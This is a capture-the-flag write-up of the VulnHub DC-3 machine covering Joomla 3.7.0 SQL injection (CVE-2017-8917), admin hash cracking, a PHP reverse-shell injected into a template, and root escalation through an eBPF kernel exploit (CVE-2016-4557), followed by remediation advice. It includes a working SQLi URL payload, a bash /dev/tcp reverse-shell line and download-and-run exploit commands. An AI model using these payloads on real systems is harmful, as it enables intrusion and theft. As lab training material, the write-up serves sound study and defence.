---
title: 'WriteUp: DC-3 | VulnHub'
date: 2026-12-22
lastmod: 2026-12-22
draft: false
tags:
- VulnHub
- Linux
- Web
- CMS
- Joomla
- SQL
- GNU/Linux
- CVE-2017-8917
- CVE-2016-4557
- SQLi
- RCE
- LPE
categories:
- WriteUps
author: MaxisFront
description: 'VulnHub DC-3 Machine | Challenge made by: DCAU | Series: DC'
image: Joomla_logo.png
hideReadingTime: false
---
> All rights reserved by **Open Source Matters, Inc.**

{{< alert info >}}

> Summary

- `Joomla! 3.7.0` Vulnerability (`CVE-2017-8917`).
- Dump of the administrator user’s web credentials.
- `RCE` exploitation via `templates` modification.
- `use-after-free` exploit via `eBPF` (`CVE-2016-4557`).
- Security recommendations to prevent and mitigate vulnerabilities on this system.

{{< /alert>}}

#### Skills Used

- Port and service enumeration.
- Use of basic GNU/Linux-based commands.
- Automated exploitation of `SQLi` (`based-error`-based) using `python`.
- `Dictionary Attack` against `bcrypt` hashes.
- `PHP` code injection into `Joomla!` templates to obtain a `reverse shell`.
- Enumeration of host technologies for subsequent privilege escalation.

#### Tools Used

- ping
- Nmap
- sudoedit
- python3
- john
- wget

------------------------------------------------------------------------

## Vulnerability Assesment and Analysis

Using `Arp-Scan`, we scan for devices by sending `ARP` requests, hoping to detect active devices through their `ARP Reply`s.

![Identificación de máquina objetivo mediante arp-scan](images/1_DC_3-arp-scan-identification.png)

> `PCS Systemtechnik GmbH` is the company that originally developed `VirtualBox`. This is identifiable by the `MAC` address `08:00:27`, which is assigned to its virtual network adapters.

The IP address of interest is identified as `192.168.1.240`. A connectivity test is performed using `ping` to determine whether communication between devices is possible:

``` bash
ping -c1 -R 192.168.1.240
```

![Recorrido de traza ICMP a máquina víctima](images/2_DC_3-ping-traceroute.png)

The ICMP trace route is successful. Thus, the TTL value is `64`, indicating a ***potential*** `Linux/Unix`-based `OS` since it is close to 64.

### Port Scanning

We performed a scan of the system’s 65,535 `TCP` ports using the `Nmap` tool, focusing on those with an “open” status:

``` bash
nmap -p- --open --min-rate 5000 -Pn -n -oN nmap-scan 192.168.1.240
```

![Enumeración de los 65535 puertos de la máquina victima](images/3_DC_3-nmap-scan.png)

> <= Important => In enterprise environments, sending large numbers of `TCP`, `ICMP`, or `UDP` packets often causes network congestion, potentially triggering an accidental `DoS` attack or causing the traffic to be blocked by monitoring systems.

### Port Enumeration

We observed that port 80 (`HTTP`) is active. From this point on, we can enumerate the service using `Nmap`.

``` bash
nmap -p80 -sCV -oN ports-enum 192.168.1.240
```

![Enumeración de servicios y versiones de puertos](images/4_DC_3-ports-enumeration.png)

After analyzing the port scan results, we can summarize them in the following table:


| Puerto | Servicio |            Versión             |                                                                                                                                          Notas                                                                                                                                           |
| :----: | :------: | :----------------------------: | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
|   80   |   HTTP   | Apache httpd 2.4.18 ((Ubuntu)) | > `Apache httpd` version released on _December 22, 2015._ Standard package included in the `Ubuntu 16.04 LTS (Xenial Xerus)`<br><br>> Potentially displays a body of articles managed by the `Joomla!` content management system (Identifiable by the `http-title` and `http-generator`) |


> Tools such as `whatweb` (command-line tool) or `Wappalyzer` (browser extension) are very useful when we want to identify only the technologies used by an HTTP service.

Based on the table, we can identify potential attack vectors against the target:

> - Port 80 (`HTTP`): Web application hosted by an outdated `Apache httpd 2.4.18` service. Potentially hosting a `CMS` called `Joomla!`, which presents a larger attack surface.

### Enumeration of the HTTP service

Before accessing the target’s website `DC-3`, we temporarily `mapping` the target IP address to the website. This is done by modifying the `/etc/hosts` file:

``` bash
sudoedit /etc/hosts
```

![Integrar IP de máquina víctima a hosts conocidos](images/5_DC_3-map-ip-into-etc-hosts.png)

After accessing `dc3.local`, we can see that the web application redirects us to the `home` page configured for `Joomla!`, which displays an article and a login panel.

![Página de inicio de la máquina DC-3](images/6_DC_3-homepage-with-login-panel.png)

Since there are no visible technical specifications, we use the `Wappalyzer` tool to identify the web technologies.

![Tecnologías identificadas mediante Wappalyzer|405](images/7_DC_3-web-software-versiones-identified-by-wappalyzer.png)

> We observe that the web application uses the `CMS` `Joomla!` (no specific version identified), as well as `PHP` and other technologies.

In environments without robust securi`hardening`, it is possible to enumerate files such as `/administrator/manifests/files/joomla.xml`. This file accurately reveals the `Joomla!` version, as well as details about the architecture, files, and folders of potential interest.

![Identificación de la versión de Joomla](images/8_DC_3-joomla-version-enumeration.png)

> It is observed that the `Joomla!` version is `3.7.0`, and that the `.htaccess` file is named `htaccess.txt`, allowing for a potential `directory listing` and access to the `joomla.xml` file.

Since `Joomla` is running a severely outdated version (dating from *April 25, 2017*), it can be inferred that it is potentially affected by the `CVE-2017-8917` vulnerability.

|                                                                                    `SQLi error-based`                                                                                     |
|:-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| `Joomla!` version `3.7.0` contains the `CVE-2017-8917` vulnerability, allowing an unauthenticated user to make `SQL` queries to the database, potentially exposing web access credentials |

### CVE-2017-8917

The `CVE-2017-8917` vulnerability, classified as an `SQLi`, affects the `CMS` `Joomla!` in version `3.7.0`, allowing an attacker to execute database queries without prior authentication.

The vulnerability stems from `Improper Input Validation`:

- The `com_fields` component, located at `administrator/componentes/com_fields/models/fields.php`, does not sanitize user input.
- The ``list[fullordering]`` parameter (within the ``getListQuery`` method) concatenates user input directly into the ``$query->order`` clause. This allows a user to send malicious ``POST`` requests targeting this parameter, enabling a `DB` data dump.

## Exploitation

From this point on, we focus on attempting to gain access to the `DC-3` system using various methods.

### Joomla: CVE-2017-8917 (SQLi)

It is possible to verify the vulnerability of the ``list[fullordering]`` parameter via the browser. To do so, we enumerate the name of the database being used:

``` http
http://dc3.local/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=1,extractvalue(1,concat(0x0a,(select/**/database())))
```

> - `?...list[fullordering]=1,...`s: Vulnerable component. The value `1` is passed for execution as `ORDER BY 1`, after which a malicious `SQL` expression is concatenated.
>
> - `extractvalue(1,...)`: An `SQL` function that searches for data in a file using `XPATH` expressions. `1` is the supposed path to the document.
>
> - `concat(0x0a,...)`: The value to be searched for is a line break (`0x0a`), which causes an `XPATH Syntax error`, displaying the incorrect line on the screen. `concat()` concatenates both the syntax error and any other provided data.
>
> - `select/**/database()`: Retrieves the name of the current database. `/**/` acts as a blank space (useful for simulating spaces, as well as for bypassing potential basic filters of a `Web Application Firewall`).

![Comprobación de la existencia de la vulnerabilidad CVE-2017-8917](images/9_DC_3-xpath-error-with-db-name.png)

`Joomla!` responded with a `500` (`Internal Server Error`), displaying the `output` of the malicious query as the result.

Since the information extraction process can consist of a single request, a `script` is created in `python` to automate data collection via `SQL` requests.

[CVE-2017-8917 PoC - Maxisfront GitHub](https://github.com/MaxisFront/CVEs-PoC-MF/tree/main/CVE-2017-8917)

> The tool is designed to send automated requests to the `DB`. Thus, responses are automatically decoded if they are in hexadecimal (useful for preventing unintended alterations to the information).
>
> Note that responses must be `31 bytes` or fewer (`0x0a` consumes 1 `byte`, which is used to trigger the error). Otherwise, they will be truncated, so multiple requests will be required to obtain a complete response.

We will now list the various tables available in the ``joomladb`` database to identify the user table used by the `CMS`. This will allow us to retrieve the administrator’s username and password (usually the first entry in the table):

``` bash
python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c "select hex(table_name) from information_schema.tables where table_schema=database() and table_name like 0x25757365727325"
```

> `0x25757365727325`: Hexadecimal `String` interpreted as `%users%`. Because the database does not properly process quotation marks, this format is used so that it can be interpreted.

![Identificación del nombre de la tabla de usuarios en la base de datos joomladb](images/10_DC_3-users-table-name.png)

> The name of the user table is identified: `d8uea_users`

The first username and password (typically the administrator) are listed:

``` bash
python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c 'select username from d8uea_users limit 1'

for value (1 31); do python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c "select substring(password,$value,30) from d8uea_users limit 1"; done
```

![Obtención de las credenciales web del usuario admin](images/11_DC_3-obtaining-web-admin-credentials.png)

> The `admin` user’s name is identified, along with their password hashed in `bcrypt` format, which is `$2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu`.

The admin is used to discover the `admin` user’s password. The `John` tool is used for this purpose:

``` bash
john --wordlist=<dictionary> --format=bcrypt <file-with-hash>
```

![Obteniendo la contraseña en texto plano del usuario web admin](images/12_DC_3-dictionary-attack-against-bcrypt-hash-password.png)

Afterward, the administrator’s credentials are used to log in to the `Joomla!` control panel.

![Acceso al panel de control de joomla como el usuario admin](images/13_DC_3-gaining-joomla-control-panel-access.png)

Access to the `Joomla!` control panel is obtained, thereby gaining control of the `CMS` and enabling actions such as installing plugins or injecting `PHP` code into a file on the remote server.

### Joomla: Establishing a Reverse Shell (PHP Injection)

To establish a remote connection, `PHP` code is injected into a `CMS` template for subsequent execution.

To do this, access the `Templates` configuration section. This can be done by entering the following address `http://dc3.local/administrator/index.php?option=com_templates&view=templates`:

![Sección de plantillas utilizadas por el sitio web](images/14_DC_3-joomla-used-templates.png)

We can see that the `prostar` template is currently in use. Therefore, we select the second option labeled “`Prostar Details and Files`.”

Proceed to modify a commonly used file (such as `index.php`). Inside this file, insert the malicious code to establish a `reverse shell`:

``` php
# index.php

<?php

exec('/bin/bash -c "bash -i >& /dev/tcp/IP/4444 0>&1"');

/**
 * @package     Joomla.Site
   ...
```

Finally, navigate to the website’s `home` directory to execute the `payload`:

![Establecimiento exitoso de una reverse shell](images/15_DC_3-gaining-server-access.png)

After gaining access to the server, an enumeration of the `host` system is performed to identify the `OS` technologies and versions.

![Enumeración del kernel y distribución del host anfitrión](images/16_DC_3-listing-host-technologies.png)

An `Ubuntu 16.04 LTS` distribution with a `Linux Kernel` `4.4.0-21-generic` is identified. Together, these technologies make the host system susceptible to the `CVE-2016-4557` vulnerability.

### eBPF Subsystem: CVE-2016-4557 (Use-After-Free)

The `CVE-2016-4557` vulnerability, classified as a `Use-After-Free` vulnerability, allows a user with low privileges to establish a `root` session. This is possible due to the continued use of a memory pointer that has already been freed.

The presence of this vulnerability depends on the following configurations:

1.  `Linux` `Kernel` kernel belonging to the `4.4.x` (`< 4.4.11`) branch or the `4.5.x` (`< 4.5.5`) branch.
2.  A `Host` with support for `bfp()` calls in the `Kernel` configuration (visible in the `/boot/config-KERNEL_VERSION` file).
3.  A user with the ability to call the `bfp()` function (visible in the path `/proc/sys/kernel/unprivileged_bpf_disabled`, where the value is `0`).
4.  A user with access to the `Filesystem in Userspace` (located at `/dev/fuse`).

The vulnerability allows an attacker to manipulate the contents of a previously freed pointer, injecting malicious instructions while impersonating the `root` user (or, if desired, causing a `Kernel Panic`).

Check whether `bpf()` calls are supported, whether they can be executed as the `www-data` user, and whether the `FUSE` device node is enabled:

``` bash
grep CONFIG_BPF_SYSCALL /boot/config-4.4.0-21-generic # y
cat /proc/sys/kernel/unprivileged_bpf_disabled # 0
ls -l /dev/fuse # crw-rw-rw-...
```

![Comprobación de configuraciones vulnerables en el servidor](images/17_DC_3-listing-vulnerable-configurations.png)

The tool checks for the necessary configurations. Afterward, it proceeds to download the `exploit` responsible for manipulating the memory address, thereby allowing us to escalate our current privileges to `root` privileges.

``` bash
mkdir -p /tmp/CVE-2016-4557 && cd $_

wget https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/39772.zip && unzip 39772.zip && tar -xvf 39772/exploit.tar

cd ebpf_mapfd_doubleput_exploit/
```

> `exploit` credits for the `CVE-2016-4557` vulnerability: [Resource developed by Google Security Research - Project Zero](https://project-zero.issues.chromium.org/issues/42452340)

After downloading and extracting the `exploit`, run the following:

``` bash
./compile.sh && ./doubleput
```

![Escalada de privilegios como el usuario root](images/18_DC_3-gaining-root-privileges.png)

We now have a `bash` session as the `root` user, taking full control of the `DC-3` system.

## Impact

An attacker without prior credentials can:

> - Dump information from the `CMS`’s `DB`, allowing access to tables such as `d8uea_users` and obtaining sensitive information such as email addresses, usernames, and passwords.

An attacker with the permissions of a regular user, such as the web`admin` (Super User) or the `www-data` system user, is capable of:

> - Inject `PHP` code into `Joomla!` engine templates, affecting both the `OS` and users interacting with the web application.
> - Establish a persistent connection via a web `web shell`, preventing loss of access after a credential rotation.
> - Enumerate the technologies used by the operating system (`Kernel` version, `BPF` system configuration, etc.), identifying potential avenues for privilege escalation.

An attacker with administrator privileges gains the ability to:

> - Manipulate `logs` to eliminate any evidence of intrusion and persistence.
> - Creating new user accounts on the host system.
> - Installing malicious `kernel` modules, gaining low-level persistence capabilities within the server.

# Summary

The `DC-3` machine exhibited a chain of vulnerabilities that, when exploited, allow for full control of the host system: Execution of an `SQLi error-based` attack against the `Joomla!` application and acquisition of privileged web credentials. `PHP Injection` in the template used by the `CMS` to obtain a `reverse shell`, leading to `Local Privilege Escalation` following the exploitation of the `eBPF` system.

The following section details the findings, their severity, and guidelines for preventing this type of vulnerability.

### Findings

> `error-based`-type `SQLi`n in the `Joomla!` `DB`

| ID  |                                                                          **Vulnerability**                                                                          |         **Severity**          |                                                                          Description                                                                           |
|:---:|:-------------------------------------------------------------------------------------------------------------------------------------------------------------------:|:-----------------------------:|:--------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF1 | CWE-89 and CWE-209: Inadequate Escaping of Special Characters in an SQL Command and Generation of Error Messages Containing Sensitive Information (`CVE-2017-8917`) | {{< exptag "critica">}} 9.8 {{</exptag >}} | `3.7.0` version of the `CMS` `Joomla!`, which lacks sanitization in the `list[fullordering]` component, allowing database information to be dumped via errors. |

{{< alert error >}}

Immediate Actions

> - Update `Joomla! 3.7.0` to `Joomla!` version `Joomla 6.2.2` in a phased manner (`4.x` and `5.x` transition branches), as well as update to `PHP 8.3.0 u 8.4`, ensuring the vulnerability `CVE-2017-8917` is patched and preventing impacts from more recent vulnerabilities.
> - Rotate credentials (web and `host`) and review new user accounts with elevated privileges.
> - Conduct an audit of `cronjobs` and potential malicious web files (potential `webshells`).
> - Implement a `Web Application Firewall` to block requests containing malicious content.
> - Implement a plugin or `serverside` configuration to mitigate potential `Brute-Force Attacks` against the authentication panel.

{{< /alert>}}

> `Use-After-Free` in the `eBPF` subsystem

| ID  |             **Vulnerability**             |         **Severity**          |                                                                                                              Description                                                                                                               |
|:---:|:-----------------------------------------:|:-----------------------------:|:--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF2 | CWE-416: Use-After-Free (`CVE-2016-4557`) | {{< exptag "alta">}} 7.8 {{</exptag >}} | `Kernel` version lower than `4.4.11`, a system supporting `bpf()` calls, as well as the `www-data` user with the ability to make `bpf()` calls and access `FUSE`, allowing for memory manipulation and privilege escalation to `root`. |

{{< alert error >}} Immediate Actions

> - Upgrade to a `Kernel >= 4.4.11` or `>= 4.5.5` branch
> - Migrate to a current `LTS` branch of `Ubuntu`, ideally backing up configuration files and installations, and then performing a clean install.
> - Disable `bpf()` calls (`/proc/sys/kernel/unprivileged_bpf_disabled=1`) for low-privileged users who do not require them.
> - Restrict access to the `/dev/fuse` device to a group of users who require it.

{{< /alert>}}

> `Directory Listing`s on `Joomla!` paths

| ID  |                   **Vulnerability**                    |            **Severity**            |                                                                                                         Description                                                                                                          |
|:---:|:------------------------------------------------------:|:----------------------------------:|:----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF3 | CWE-548: Information Disclosure via Directory Listings | {{< exptag "media">}} Medium {{</exptag >}} | An `.htaccess` file named `htaccess.txt`, allowing directory listings such as `administrator/manifests/files`, which enables access to files containing information and the architecture of the `CMS`, such as `joomla.xml`. |

{{< alert error >}} Immediate Actions

> - Configure the `.htaccess` file, name it appropriately, and verify that it is functional.
> - Disable directory listing at the server level using ``Options -Indexes`` to prevent potential configuration errors in the ``.htaccess`` file.
> - Restrict access to files containing sensitive information, such as `joomla.xml`.

{{< /alert>}}
